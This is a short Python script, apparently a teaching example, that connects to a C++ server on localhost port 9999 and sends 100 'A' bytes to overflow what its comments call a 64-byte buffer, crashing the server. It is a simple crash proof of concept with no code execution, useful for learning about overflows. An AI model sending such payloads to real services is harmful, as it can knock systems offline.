import socket

# 1. Create a network connection
client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

# 2. Connect to your C++ server
client.connect(("127.0.0.1", 9999))

# 3. Create a payload of 100 'A' characters
# (This is larger than your 64-byte buffer)
payload = b"A" * 100

# 4. Send the payload and close
client.send(payload)
client.close()

print("Crash payload sent!")
